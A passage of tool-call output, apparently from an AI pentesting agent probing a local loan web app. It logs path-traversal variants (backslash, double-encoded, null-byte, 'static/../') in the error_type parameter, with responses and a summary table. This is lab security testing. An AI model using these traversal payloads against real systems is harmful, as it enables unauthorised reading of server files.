    <script src="/static/js/bootstrap.bundle.min.js"></script>
</body>
</html>
Keyword Match: not found

--- Request #4 ---
URL: http://127.0.0.1:32820/error?error_message=test&error_type=..%5Cnot_implemented.html
Path: /error?error_message=test&error_type=..%5Cnot_implemented.html
HTTPS: false
Status: 500
Size: 265 bytes
Duration: 16ms
request #4 packet (preview):
GET /error?error_message=test&error_type=..%5Cnot_implemented.html HTTP/1.1
Host: 127.0.0.1:32820
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw10zQ.n_0k-waIJORKlXSdcrERBOUhfY4; HttpOnly; Path=/


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2050338860.txt
Response:
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Mon, 30 Nov 2026 13:07:39 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

Keyword Match: not found

--- Request #5 ---
URL: http://127.0.0.1:32820/error?error_message=test&error_type=not_implemented.html%2F
Path: /error?error_message=test&error_type=not_implemented.html%2F
HTTPS: false
Status: 200
Size: 2031 bytes
Duration: 11ms
request #5 packet (preview):
GET /error?error_message=test&error_type=not_implemented.html%2F HTTP/1.1
Host: 127.0.0.1:32820
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw10zQ.n_0k-waIJORKlXSdcrERBOUhfY4; HttpOnly; Path=/


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1792351447.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:07:39 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 2031

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Error</title>
    <link href="/static/css/bootstrap.min.css" rel="stylesheet">
    <link rel="stylesheet" href="/static/css/style.css">
    <style>
        .error-container {
            margin-top: 50px;
            text-align: center;
        }
        .error-message {
            font-size: 24px;
            color: red;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="row justify-content-between mt-5">
            <div class="col-md-9">
                <h2>Error!</h2>
                
                    <div class="error-content">
                        <div class="error-feature">
    <h3>Feature Not Implemented</h3>
    <p>An error occurred.</p>
</div>
                    </div>
                
                <a href="/home" class="btn btn-primary">Back to Home</a>
            </div>
            <div class="col-md-3">
                <div class="card">
                    <div class="card-body">
                        <h5 class="card-title">Navigation</h5>
                        <ul class="list-group">
                            <li class="list-group-item"><a href="/home">Home</a></li>
                            <li class="list-group-item"><a href="/profile">Profile</a></li>
                            <li class="list-group-item"><a href="/error?error_type=not_implemented.html&amp;error_message=The+%60Loan+Request%60+feature+is+not+implemented+yet.">Loan Request</a></li>
                            <li class="list-group-item"><a href="/loan_details">Loan Details</a></li>
                            <li class="list-group-item"><a href="/logout">Exit</a></li>
                        </ul>
                    </div>
                </div>
            </div>
        </div>
    </div>
    <!-- Bootstrap Bundle with Popper -->
    <script src="/static/js/bootstrap.bundle.min.js"></script>
</body>
</html>
Keyword Match: not found

--- Request #6 ---
URL: http://127.0.0.1:32820/error?error_message=test&error_type=%252e%252e%252ftemplates%252fnot_implemented.html
Path: /error?error_message=test&error_type=%252e%252e%252ftemplates%252fnot_implemented.html
HTTPS: false
Status: 500
Size: 265 bytes
Duration: 13ms
request #6 packet (preview):
GET /error?error_message=test&error_type=%252e%252e%252ftemplates%252fnot_implemented.html HTTP/1.1
Host: 127.0.0.1:32820
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw10zQ.n_0k-waIJORKlXSdcrERBOUhfY4; HttpOnly; Path=/


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2690701958.txt
Response:
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Mon, 30 Nov 2026 13:07:39 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

Keyword Match: not found

--- Request #7 ---
URL: http://127.0.0.1:32820/error?error_message=test&error_type=not_implemented.html%2500
Path: /error?error_message=test&error_type=not_implemented.html%2500
HTTPS: false
Status: 500
Size: 265 bytes
Duration: 8ms
request #7 packet (preview):
GET /error?error_message=test&error_type=not_implemented.html%2500 HTTP/1.1
Host: 127.0.0.1:32820
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw10zQ.n_0k-waIJORKlXSdcrERBOUhfY4; HttpOnly; Path=/


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1756898694.txt
Response:
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Mon, 30 Nov 2026 13:07:39 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

Keyword Match: not found

--- Request #8 ---
URL: http://127.0.0.1:32820/error?error_message=test&error_type=templates%2Fnot_implemented.html
Path: /error?error_message=test&error_type=templates%2Fnot_implemented.html
HTTPS: false
Status: 500
Size: 265 bytes
Duration: 17ms
request #8 packet (preview):
GET /error?error_message=test&error_type=templates%2Fnot_implemented.html HTTP/1.1
Host: 127.0.0.1:32820
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw10zQ.n_0k-waIJORKlXSdcrERBOUhfY4; HttpOnly; Path=/


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3509772232.txt
Response:
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Mon, 30 Nov 2026 13:07:39 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

Keyword Match: not found

--- Request #9 ---
URL: http://127.0.0.1:32820/error?error_message=test&error_type=static%2F..%2Fnot_implemented.html
Path: /error?error_message=test&error_type=static%2F..%2Fnot_implemented.html
HTTPS: false
Status: 200
Size: 2031 bytes
Duration: 9ms
request #9 packet (preview):
GET /error?error_message=test&error_type=static%2F..%2Fnot_implemented.html HTTP/1.1
Host: 127.0.0.1:32820
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw10zQ.n_0k-waIJORKlXSdcrERBOUhfY4; HttpOnly; Path=/


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-124956191.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:07:39 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 2031

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Error</title>
    <link href="/static/css/bootstrap.min.css" rel="stylesheet">
    <link rel="stylesheet" href="/static/css/style.css">
    <style>
        .error-container {
            margin-top: 50px;
            text-align: center;
        }
        .error-message {
            font-size: 24px;
            color: red;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="row justify-content-between mt-5">
            <div class="col-md-9">
                <h2>Error!</h2>
                
                    <div class="error-content">
                        <div class="error-feature">
    <h3>Feature Not Implemented</h3>
    <p>An error occurred.</p>
</div>
                    </div>
                
                <a href="/home" class="btn btn-primary">Back to Home</a>
            </div>
            <div class="col-md-3">
                <div class="card">
                    <div class="card-body">
                        <h5 class="card-title">Navigation</h5>
                        <ul class="list-group">
                            <li class="list-group-item"><a href="/home">Home</a></li>
                            <li class="list-group-item"><a href="/profile">Profile</a></li>
                            <li class="list-group-item"><a href="/error?error_type=not_implemented.html&amp;error_message=The+%60Loan+Request%60+feature+is+not+implemented+yet.">Loan Request</a></li>
                            <li class="list-group-item"><a href="/loan_details">Loan Details</a></li>
                            <li class="list-group-item"><a href="/logout">Exit</a></li>
                        </ul>
                    </div>
                </div>
            </div>
        </div>
    </div>
    <!-- Bootstrap Bundle with Popper -->
    <script src="/static/js/bootstrap.bundle.min.js"></script>
</body>
</html>
Keyword Match: not found

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /error?error_message=test&error_type=..%2Ftemplates%2Fnot_implemented.html | 200 | 2031 | 25ms | 
2 | /error?error_message=test&error_type=.%2Fnot_implemented.html | 200 | 2031 | 18ms | 
3 | /error?error_message=test&error_type=js%2F..%2Fnot_implemented.html | 200 | 2031 | 15ms | 
4 | /error?error_message=test&error_type=..%5Cnot_implemented.html | 500 | 265 | 16ms | 
5 | /error?error_message=test&error_type=not_implemented.html%2F | 200 | 2031 | 11ms | 
6 | /error?error_message=test&error_type=%252e%252e%252ftemplates%252fnot_implemented.html | 500 | 265 | 13ms | 
7 | /error?error_message=test&error_type=not_implemented.html%2500 | 500 | 265 | 8ms | 
8 | /error?error_message=test&error_type=templates%2Fnot_implemented.html | 500 | 265 | 17ms | 
9 | /error?error_message=test&error_type=static%2F..%2Fnot_implemented.html | 200 | 2031 | 9ms | 

[info] multi-packet summary: requests=9, sent=9, responses=9, filtered=0, errors=0, status=map[200:5 500:4]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/23_session_20261130_af64f/task_react-http12700132820do_you_know_tha-3MpOITwQ/tool_calls/8_do_http_request_traversal_variants/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/23_session_20261130_af64f/task_react-http12700132820do_you_know_tha-3MpOITwQ/tool_calls/8_do_http_request_traversal_variants/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/23_session_20261130_af64f/task_react-http12700132820do_you_know_tha-3MpOITwQ/tool_calls/8_do_http_request_traversal_variants/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/23_session_20261130_af64f/task_react-http12700132820do_you_know_tha-3MpOITwQ/tool_calls/8_do_http_request_traversal_variants/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/23_session_20261130_af64f/task_react-http12700132820do_you_know_tha-3MpOITwQ/tool_calls/8_do_http_request_traversal_variants/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/23_session_20261130_af64f/task_react-http12700132820do_you_know_tha-3MpOITwQ/tool_calls/8_do_http_request_traversal_variants/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/23_session_20261130_af64f/task_react-http12700132820do_you_know_tha-3MpOITwQ/tool_calls/8_do_http_request_traversal_variants/manifest.json)
